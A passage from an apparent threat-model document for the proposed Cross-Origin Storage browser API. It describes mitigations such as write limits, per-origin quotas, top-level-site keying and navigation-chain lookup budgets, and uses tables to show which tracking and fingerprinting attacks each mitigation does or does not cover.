| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪                    | Out of reach, since it writes and reads nothing.                                                                                                                                                                                                             |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡 (if users decline) | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                                       |

The cost falls on both sides. The disclosure is hard to put to a user: the
permission has no visible effect either way, the user cannot check what was read
afterwards, and the honest phrasing, that this site wants to know which files
other sites left on the device, describes a mechanism most people have no model
for. Per-origin and per-resource prompts multiply that decision across the web,
which is the decision fatigue that has degraded other permissions over time.
Friction also works directly against the feature, since a shared cache pays off
when the second site gets its hit with no ceremony, and a prompt on every new
origin removes most of what motivates COS. The per-resource variant is the one
that can be explained concretely, naming the multi-gigabyte model the user
already has, and it is also the one that scales worst.

### Mitigation 7 (M7): Developer guidance

The user agent tells developers what a write exposes, at the moment they write
it, through the DevTools Issues panel or a console warning. This earns a place
among the mitigations because Attacks 6 and 7 need a site whose storage varies
with its users' state, that site is attacking nobody, and nothing in its own
telemetry will ever show that it leaked. Guidance is the only mitigation here
aimed at the supply of leaky writes.

Cases worth a message: a write declaring `origins: '*'` for a hash the PHL does
not carry, which the user agent silently narrows to same-site; a write whose
bytes differ per user, which is the shape of a minted identifier; a write on a
path that only an authenticated session reaches; and an `origins` list that the
[`Cross-Origin-Storage-Allow-Origin`](README.md#the-cross-origin-storage-allow-origin-header)
header trimmed. The explainer already calls for console warnings on the last of
these (see
[Resource visibility upgrades](README.md#resource-visibility-upgrades)). For the
first, the message has to name the outcome, since the call itself succeeded:

> ⚠️ Cross-Origin Storage: `origins: '*'` was requested for a hash that is not
> on the Public Hash List. The entry is readable by same-site origins only.

#### Coverage

| Attack                                                                                                          | Covered          | Description                                                                                                                                                                                   |
| --------------------------------------------------------------------------------------------------------------- | ---------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | ⚪               | Not reached. A deliberate attacker reads the warning as confirmation that the write worked.                                                                                                   |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡               | Partially. A site warned that a distinctive resource is going out globally may narrow its sharing scope, which shortens the deployment map an attacker reads answers against.                 |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | 🟡 (supply side) | Reached on the supply side, which nothing else here addresses. It needs a site that made its own state observable without meaning to, and a warning at write time is what tells that site so. |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡 (supply side) | Same as [A6](#attack-6-a6-induced-write-as-a-state-oracle).                                                                                                                                   |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪               | Same as [A1](#attack-1-a1-supercookie).                                                                                                                                                       |

Guidance changes what honest sites deploy, which is the supply side of
Attacks 4, 6, and 7, and removing a site's unwitting cooperation is a defense no
demand-side mitigation can supply. It constrains a deliberate attacker not at
all.

### Mitigation 8 (M8): A write limit on count and bytes

Writes count as well as reads. Every completed write costs one unit against a
small allowance and its bytes against a byte allowance, both charged when the
write closes and the browser knows the real size, so a site storing one
multi-gigabyte model spends bytes and barely touches the count, and a tracker
storing 64 files of a few hundred bytes each hits the count at once. The two
shapes separate cleanly: the files COS exists to share run from 8 MB to several
gigabytes, and the files an identifier is made of have to be small enough to
afford dozens of them. Switching to large marker resources to escape the count
means pushing gigabytes onto the device for 32 bits, which the storage limit
stops and the user's bandwidth bill notices.

#### Coverage

| Attack                                                                                                          | Covered         | Description                                                                                                                                                                                      |
| --------------------------------------------------------------------------------------------------------------- | --------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (write side) | Reached across all four variants, on the side the lookup budget misses. Sixty-four marker resources fit in about 48 KB, so counting small writes is what makes planting an identifier expensive. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪              | Out of reach. It writes nothing.                                                                                                                                                                 |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪              | Out of reach. The writes belong to the victim site, at ordinary volume, and the attacker writes nothing.                                                                                         |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | ⚪              | Same as [A6](#attack-6-a6-induced-write-as-a-state-oracle).                                                                                                                                      |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | 🟡              | Reached, and this is the first mitigation aimed at it. Flooding is writing at volume, which is exactly what the byte allowance meters.                                                           |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪              | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                           |

Mitigation 9 bounds a different thing. It caps what one origin holds at any
moment, and an attacker spread across sixteen subdomains gets sixteen of them.
Keyed like the lookup budget, to the top-level site, a write limit is one
allowance however many origins a page brings, which is the opening the storage
limit leaves in [Attack 8](#attack-8-a8-cache-flooding-to-force-eviction).

### Mitigation 9 (M9): A per-origin storage limit

Each origin can store only so much in COS, and a write that would take it over
rejects when it closes with a `QuotaExceededError` (see
[Storage and write limits](README.md#storage-and-write-limits)). The limit is
keyed to the origin, so what it bounds is how much any one origin holds at a
time, and sixteen subdomains buy sixteen limits.

#### Coverage

| Attack                                                                                                          | Covered | Description                                                                                                                                   |
| --------------------------------------------------------------------------------------------------------------- | ------- | --------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡      | Bounds the identifier. Marker resources have to fit inside the limit, and eviction takes them back, so the tracker rewrites it on each visit. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪      | Out of reach. It writes nothing.                                                                                                              |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪      | Out of reach. The writes belong to the victim site, which stores one ordinary resource.                                                       |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | ⚪      | Same as [A6](#attack-6-a6-induced-write-as-a-state-oracle).                                                                                   |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | 🟡      | Bounds what one origin holds, which is what flooding spends. Sixteen subdomains buy sixteen limits, so it slows the flood without ending it.  |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪      | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                        |

### Mitigation 10 (M10): Sharing scopes keyed to the top-level site

The spec adopts this
([COS entries](https://wicg.github.io/cross-origin-storage/#cos-entries)). Every
write records the site of its top-level origin alongside the access it adds: the
storing origin's own access, the same-site default that follows from it, and any
`origins` list. That access then holds only for reads under that same top-level
site. The global scope stays unkeyed, since the PHL, GREASE'ing, and the lookup
budget already govern it. Top-level writes are keyed too, so a tracker can't
write its markers during one top-level visit, through a bounce for example, and
read them back from its frames everywhere. A top-level page reads what it stored
as before, since it reads under its own site.

A list written first-party, by a top-level page or a frame same-site with it,
also admits the listed origins wherever they run first-party. That keeps
restricted sharing between top-level sites working, which is what the list scope
is for, and it is also why Variants 3 and 4 of Attack 1 survive this mitigation.

A list written from a cross-site frame needs the key as well. For the imperative
API the
[`Cross-Origin-Storage-Allow-Origin`](README.md#the-cross-origin-storage-allow-origin-header)
header comes from the writing document's response, which for a frame is the
tracker's own server, so an unkeyed list naming the frame's own origin or a
sibling subdomain would carry the identifier just as well.

Under any other top-level site, the same frame is an ordinary origin for that
entry. Its lookup is a cross-site lookup, counted by
[Mitigation 1](#mitigation-1-m1-cross-site-lookup-budget), gated by
Mitigations 5 and 6, and successful only through the global scope for a hash on
the PHL. This is the key storage partitioning already puts on a third-party
frame's cookies, IndexedDB, and Cache Storage, applied to the one kind of COS
access that lacked it.

The cost is the cross-site hit for files an embed stores off the PHL. A video
player frame's custom decoder is downloaded once per top-level site, as the
partitioned HTTP cache treats it today. Files on the PHL written with `'*'` hit
on every site, and those are the popular libraries, fonts, and models COS exists
to share.

#### Coverage

| Attack                                                                                                          | Covered   | Description                                                                                                                                                                                                                                  |
| --------------------------------------------------------------------------------------------------------------- | --------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | ✅ (A1.1) | Closes Variant 1. The frame's marker resources stay readable on the site that planted them, and anywhere else they need the PHL, which minted hashes never reach. Variants 2 and 3 write as the top-level site, which this leaves unchanged. |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | ⚪        | Out of reach. It reads through the global scope, which this leaves unkeyed.                                                                                                                                                                  |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪        | Out of reach. The victim site writes as the top-level page.                                                                                                                                                                                  |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | ⚪        | Same as [A6](#attack-6-a6-induced-write-as-a-state-oracle).                                                                                                                                                                                  |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪        | Out of reach. Keying a sharing scope frees no space.                                                                                                                                                                                         |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪        | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                                                                       |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | ⚪        | Out of reach. Variant 2 runs in a frame, and it reads files the frame never wrote, through the global scope.                                                                                                                                 |

This closes the variant without naming anyone, which a blocklist
([Mitigation 4](#mitigation-4-m4-tighter-limits-for-origins-on-a-blocklist))
cannot do: a frame origin no list carries yet, such as a comment widget with a
real product, is closed off the same as a known tracker.

### Mitigation 11 (M11): A budget carried across navigations the user did not make

A top-level page earns an allowance of its own only when the user brought it
there: from the browser's own UI, such as the address bar or a bookmark, or
through a user activation, such as a click on a link. Any other top-level page
draws on the allowance of the page that navigated it, which may itself be
drawing on another's, so a whole chain shares the allowance of the page where it
began. The browser records how each navigation began as part of the navigation
itself, so the rule needs nothing from the page or the server. A server-side
redirect continues the same navigation, so a click that passes through an ad
network's redirects still lands with an allowance of its own.

These are the same facts that
[Fetch Metadata](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Sec-Fetch-Mode)
request headers report to servers. A navigation started from the browser's UI
carries `Sec-Fetch-Site: none`, and one triggered by user activation carries
`Sec-Fetch-User: ?1`. A server that receives `Sec-Fetch-Site: cross-site`
without `Sec-Fetch-User` can tell that the page it serves will share another
page's allowance until the user interacts with it. `Sec-Fetch-Mode` is
`navigate` on every hop of
[Attack 9, Variant 2](#variant-2-a92-several-sites-along-a-navigation-chain), so
it carries none of this.

A page also earns its own allowance once the user interacts with it, through the
same user activation that
[Mitigation 2](#mitigation-2-m2-a-user-gesture-before-the-global-scope-applies)
asks of a write before it reaches the global scope. Reads stay free of any
gesture: a page that loads a cached model on arrival still does, and the gesture
decides only whose allowance pays for the lookup. Each extra allowance therefore
costs one user activation, on a page of a site the user did not choose to visit.
Popup blockers allow one popup per activation, so a single click cannot open
several fresh allowances at once.

A dedicated worker draws on its page's allowance. A service worker or shared
worker has no page of its own, so it draws on its site's allowance only once the
user has brought up a page of that site by one of these routes or interacted
with one. That keeps a hop from handing its lookups to a worker it registers.

The cost falls on sites reached through a client-side redirect, such as a link
shortener that forwards with `<meta http-equiv="refresh">` or a sign-in flow
that submits a form from script. Until the user interacts with the landing page,
its cross-site lookups draw on the redirector's allowance, and a redirector that
forwards to many sites pools them into one. A page can also spend its own
allowance before navigating another site's page, which leaves that page without
cross-site hits until the user interacts with it. Lookups for files the landing
site stored itself stay free in both cases, and a refused lookup falls back to
the network like a miss.

The write limit is keyed to the top-level site like the budget, so a chain
multiplies it the same way. Carrying it along the chain under the same rule
would reach Attack 8 across sites as well. This mitigation applies to lookups
only.

#### Coverage

| Attack                                                                                                          | Covered        | Description                                                                                                                                                                           |
| --------------------------------------------------------------------------------------------------------------- | -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 (A1.2–A1.4) | Carries Mitigation 1's bound on the reads to a chain, so a tracker cannot read 32 markers back in one pass by sending the tab through four of its own sites.                          |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡             | Carries Mitigation 1's bound to a chain, so the sites a tracker sends the tab through share one allowance.                                                                            |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡             | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡             | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | ⚪             | Untouched. One probe suffices, so no chain is needed.                                                                                                                                 |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | ⚪             | Untouched. Two lookups suffice, so no chain is needed.                                                                                                                                |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡             | Same as [A2](#attack-2-a2-cache-based-fingerprinting).                                                                                                                                |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | ⚪             | Out of reach. It writes, and this mitigation moves only the lookup budget.                                                                                                            |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | 🟡 (A9.2)      | Bounds Variant 2 to one fresh allowance per user activation. A chain that navigates on its own shares the allowance of its first page, so four hops yield eight answers between them. |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | ⚪             | Out of reach. A reload stays on its own site, where Mitigation 3 already holds the count.                                                                                             |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ⚪             | Out of reach. It concerns what the count covers.                                                                                                                                      |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡 (A12.1)     | Carries Mitigation 1's bound on Variant 1 to a chain, so repeats cannot be spread across sites.                                                                                       |

The residual is a chain the user clicks through, one hop at a time. Browsers'
bounce-tracking mitigations and link decoration filtering reach that remainder
from the other side, since the token that joins the slices travels in the URL.
This mitigation does not depend on either.

## Coverage gaps

| Attack                                                                                                          | Covered by                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | Degree                                                                                           |
| --------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------ |
| [A1: Supercookie](#attack-1-a1-supercookie)                                                                     | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M2](#mitigation-2-m2-a-user-gesture-before-the-global-scope-applies)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M5](#mitigation-5-m5-availability-tied-to-third-party-cookies))[^discarded] 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M8](#mitigation-8-m8-a-write-limit-on-count-and-bytes)) 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make)) | Partially. M10 closes A1.1, and A1.3 and A1.4 stand as residual risk, paced by the lookup budget |
| [A2: Cache-based fingerprinting](#attack-2-a2-cache-based-fingerprinting)                                       | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M5](#mitigation-5-m5-availability-tied-to-third-party-cookies))[^discarded] 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                                                         | Partially                                                                                        |
| [A3: Attribute inference](#attack-3-a3-attribute-inference)                                                     | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M5](#mitigation-5-m5-availability-tied-to-third-party-cookies))[^discarded] 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                                                         | Partially, and 8 lookups already yield a cohort                                                  |
| [A4: History sniffing](#attack-4-a4-history-sniffing)                                                           | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M7](#mitigation-7-m7-developer-guidance)) 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                                                                                           | Partially                                                                                        |
| [A5: Targeted de-anonymization](#attack-5-a5-targeted-de-anonymization)                                         | 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded]                                                                                                                                                                                                                                                                                                                                                                                                                                           | Not reached, since M6 is discarded                                                               |
| [A6: Induced write as a state oracle](#attack-6-a6-induced-write-as-a-state-oracle)                             | 🟡 ([M2](#mitigation-2-m2-a-user-gesture-before-the-global-scope-applies)) 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M7](#mitigation-7-m7-developer-guidance))                                                                                                                                                                                                                                                                                                                 | Partially, and the passive variant survives                                                      |
| [A7: Query oracle through result-dependent caching](#attack-7-a7-query-oracle-through-result-dependent-caching) | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M2](#mitigation-2-m2-a-user-gesture-before-the-global-scope-applies)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M7](#mitigation-7-m7-developer-guidance)) 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                | Partially, and M2 blocks the induced load                                                        |
| [A8: Cache flooding](#attack-8-a8-cache-flooding-to-force-eviction)                                             | 🟡 ([M8](#mitigation-8-m8-a-write-limit-on-count-and-bytes)) 🟡 ([M9](#mitigation-9-m9-a-per-origin-storage-limit))                                                                                                                                                                                                                                                                                                                                                                                  | Partially, and M9 alone lets extra origins multiply it                                           |
| [A9: Sybil attack on the budget](#attack-9-a9-sybil-attack-on-the-budget)                                       | ✅ ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                                                                                                                                                                                                                                                                        | Partially. M1 closes A9.1, and M11 holds A9.2 to one fresh allowance per user activation         |
| [A10: Rate-limit evasion by reload](#attack-10-a10-rate-limit-evasion-by-reload)                                | 🟡 ([M2](#mitigation-2-m2-a-user-gesture-before-the-global-scope-applies)) ✅ ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs))                                                                                                                                                                                                                                                                                                                                                        | Completely                                                                                       |
| [A11: Combining integration points](#attack-11-a11-cross-site-leak-by-combining-cos-integration-points)         | ✅ ([M1](#mitigation-1-m1-cross-site-lookup-budget))                                                                                                                                                                                                                                                                                                                                                                                                                                                 | Completely                                                                                       |
| [A12: GREASE'ing evasion](#attack-12-a12-greaseing-evasion)                                                     | 🟡 ([M1](#mitigation-1-m1-cross-site-lookup-budget)) 🟡 ([M3](#mitigation-3-m3-a-count-that-survives-reloads-and-tabs)) 🟡 ([M6](#mitigation-6-m6-permission-prompts))[^discarded] 🟡 ([M11](#mitigation-11-m11-a-budget-carried-across-navigations-the-user-did-not-make))                                                                                                                                                                                                                          | Partially, and A12.3 is not addressed                                                            |
| [A13: Existence oracle through in-progress writes](#attack-13-a13-existence-oracle-through-in-progress-writes)  | None needed                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | Ruled out by design                                                                              |
| [A14: Timing side channel](#attack-14-a14-timing-side-channel)                                                  | None needed                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | Ruled out by design                                                                              |

[^discarded]:
    Considered and discarded. The mitigation's own section keeps the reasons.
    The degree in the last column does not count it.

Attack 1 splits by variant. Variant 1 reads back what its own frame origin
stored, which Mitigations 1 and 2 leave alone, so without Mitigation 10 only the
write limit and a blocklist would reach it, and only once a list names the
frame. The spec adopts Mitigation 10, which closes it by keying that access to
the top-level site. Variants 3 and 4 stand as residual risk of the list scope.
Variant 3 needs the operator's own header, and it links sites under that
operator's control. Variant 4 makes the tracker the operator for a moment
through a redirect, and the list cap, the write limit, and browsers'
bounce-tracking mitigations bound it. Both read through a first-party `origins`
list written under another top-level site, which the lookup budget charges, so
either one recovers an identifier only as fast as the budget allows (see
[Variant 3](#variant-3-a13-through-the-list-scope) and
[Variant 4](#variant-4-a14-through-the-trackers-own-first-party-list)).

Attack 5 is the one no mitigation the explainer lists reaches. Each of
Mitigations 1 through 4 bounds something the attack does not need: volume
(Mitigations 1 and 3), the write side (Mitigation 2), or sites already known to
be bad (Mitigation 4). Targeted de-anonymization spends one probe, writes
nothing, and runs from a site nobody has flagged, so it passes through all four
untouched.

GREASE'ing is the design feature that would answer it, by making a single
negative unreliable. The size-proportionate rule withholds GREASE'ing from files
whose spurious re-download would be disproportionate, which is exactly the class
of large, rare files the attack is strongest on, so the answer stays noise-free
where it identifies best, and [Attack 12](#attack-12-a12-greaseing-evasion)
turns that same exemption against GREASE'ing wholesale. The permission prompt
was the only mitigation under discussion that reached this attack, by bounding
whether a site may ask at all, and it is discarded
([Mitigation 6](#mitigation-6-m6-permission-prompts)). Everything else above
bounds how many lookups a site may make, and one lookup is all this attack
needs. Only lying about large files would mitigate it, and no mitigation does so
today.

Mitigation 5 appears in the rows above where its argument would hold, marked as
discarded. It would have acted on all of them at once: wherever third-party
cookies are off it would remove every attack that crosses a site boundary, and
wherever they are on it would change none of them. Its comparison, that a
tracker able to run these lookups held a third-party cookie already, covers
Attacks 1 through 3 only. Attacks 4 through 7 reach sites the tracker never
touched, which no third-party cookie reports. That gap, and the mitigation's
absence from browsers that have already removed third-party cookies, is why it
was discarded. The degrees above rest on the other mitigations, so COS behaves
the same whatever the user's cookie settings.

Attack 8 is reached by Mitigations 8 and 9. The storage limit is keyed to the
origin, and the lookup budget is keyed to the top-level site precisely because
an attacker brings as many origins as it cares to
([Attack 9](#attack-9-a9-sybil-attack-on-the-budget)). The write limit is keyed
the same way, which carries that lesson to the write path.

Attack 12 is the only attack here aimed at a mitigation the rest of the document
treats as given. Variants 1 and 2 turn on one unsettled specification detail,
which inputs GREASE'ing bases its lying on, and the lookup budget prices the
repeats Variant 1 needs. Variant 3 answers to nothing on this list. The
size-proportionate rule withholds noise from large files for a performance
reason that stands on its own, and those are the files an attacker most wants to
ask about, so Variant 3 and Attack 5 share one opening and will share one fix or
none.

Attacks 6 and 7 are the only two that need a party who is not attacking anyone,
which is why Mitigation 7 reaches them most directly, and Attack 4 only in part.
Their exposure shrinks as sites learn what their own writes disclose, making
developer guidance the one mitigation surface here whose reach grows with
adoption.
